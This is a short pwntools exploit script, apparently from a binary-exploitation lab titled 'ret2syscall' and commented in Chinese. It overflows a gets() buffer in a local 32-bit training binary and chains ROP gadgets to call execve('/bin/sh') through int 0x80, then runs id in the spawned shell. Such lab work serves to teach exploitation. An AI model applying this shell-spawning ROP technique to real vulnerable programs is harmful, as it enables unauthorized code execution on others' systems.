#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2syscall
目标程序：ret2syscall (32位, 开启 NX)
漏洞：main() 中 gets() 栈溢出；二进制中无 system，但 data 段存在 "/bin/sh"。
利用：通过 ROP gadget 构造系统调用 execve("/bin/sh", 0, 0)：
      int 0x80 触发，eax=0xb(execve 调用号), ebx="/bin/sh", ecx=0, edx=0。
gadget（ROPgadget 搜索）：
  pop eax ; ret               0x080bb196
  pop edx ; pop ecx ; pop ebx ; ret   0x0806eb90
  int 0x80                    0x08049421
"/bin/sh" : 0x080be408
偏移：0x70
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')
elf = ELF('./ret2syscall')

offset       = 0x70
pop_eax      = 0x080bb196
pop_edx_ecx_ebx = 0x0806eb90
int_0x80     = 0x08049421
binsh        = 0x080be408

io = process('./ret2syscall')

payload  = b'A' * offset
payload += p32(pop_eax)       + p32(0xb)            # eax = execve 调用号
payload += p32(pop_edx_ecx_ebx) + p32(0) + p32(0) + p32(binsh)  # edx=0 ecx=0 ebx=/bin/sh
payload += p32(int_0x80)
io.sendline(payload)

io.sendline(b'id')
io.sendline(b'echo ===PWNED_ret2syscall===')
io.sendline(b'exit')
print(io.recvall(timeout=8).decode(errors='ignore'))
